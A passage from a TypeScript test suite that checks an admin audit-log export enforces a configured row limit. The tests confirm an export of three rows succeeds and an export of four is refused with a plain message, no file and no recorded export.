          occurredAt: new Date(`${quietDay}T10:${String(minute).padStart(2, '0')}:00.000Z`),
          actorId: null,
          action: 'report.exported',
          targetType: 'report',
          targetId: 'stock',
          data: { report: 'stock', from: null, to: null, status: null, rows: 0 },
        },
      });

    beforeAll(async () => {
      limited = await createTestApp({ env: { EXPORT_MAX_ROWS: '3' } });
      chief = new TestBrowser(limited.url);
      await chief.signIn(adminUser.email, adminUser.password);
      // A day between 1971 and 1998 with no entry yet.
      do {
        const days = 400 + Math.floor(Math.random() * 10_000);
        quietDay = new Date(days * 86_400_000).toISOString().slice(0, 10);
      } while (
        (await testApp.prisma.auditEvent.count({
          where: {
            occurredAt: {
              gte: new Date(`${quietDay}T00:00:00.000Z`),
              lt: new Date(new Date(`${quietDay}T00:00:00.000Z`).getTime() + 86_400_000),
            },
          },
        })) > 0
      );
      for (const minute of [1, 2, 3]) await entryOn(minute);
    });
    afterAll(async () => {
      await limited.close();
    });

    const taken = async (query: string): Promise<ExportAnswer> =>
      exportAnswerSchema.parse(await ok(await chief.get(`/admin/exports/audit?${query}`)));

    it('says how many rows a file may hold', async () => {
      const list = exportListSchema.parse(await ok(await chief.get('/admin/exports')));
      expect(list.rowLimit).toBe(3);
    });

    it('is made when it has as many rows as a file may hold', async () => {
      const answer = await taken(`from=${quietDay}&to=${quietDay}`);

      expect(answer).toMatchObject({ status: 'ready', rowCount: 3, rowLimit: 3 });
      expect(await taken(`from=${quietDay}&to=${quietDay}&check=1`)).toEqual({
        status: 'counted',
        report: 'audit',
        rowCount: 3,
        rowLimit: 3,
      });
    });

    it('is refused whole with one row more, in plain words, and nothing is recorded', async () => {
      await entryOn(4);
      const before = await exportsRecorded({ targetId: 'audit' });

      const response = await chief.get(`/admin/exports/audit?from=${quietDay}&to=${quietDay}`);
      // Not a fault: the page shows the message and the filters.
      expect(response.status).toBe(200);
      const raw = (await response.json()) as Record<string, unknown>;
      expect(raw).toEqual({
        status: 'too_many_rows',
        report: 'audit',
        rowCount: 4,
        rowLimit: 3,
        message: exportTooManyRowsMessage(4, 3),
      });
      expect(raw.message).toBe(
        'This would be 4 rows, and a file holds at most 3. Choose fewer days or one status, and try again.',
      );
      // No file, not even the first rows of one.
      expect(Object.keys(raw)).not.toContain('content');
      expect(Object.keys(raw)).not.toContain('fileName');

      expect((await taken(`from=${quietDay}&to=${quietDay}&check=1`)).status).toBe('too_many_rows');
      expect(await exportsRecorded({ targetId: 'audit' })).toBe(before);

      // The same report with the limit of the other server is made.
      const whole = await fileOf(admin, 'audit', `from=${quietDay}&to=${quietDay}`);
      expect(whole.rowCount).toBe(4);
    });
  });
});
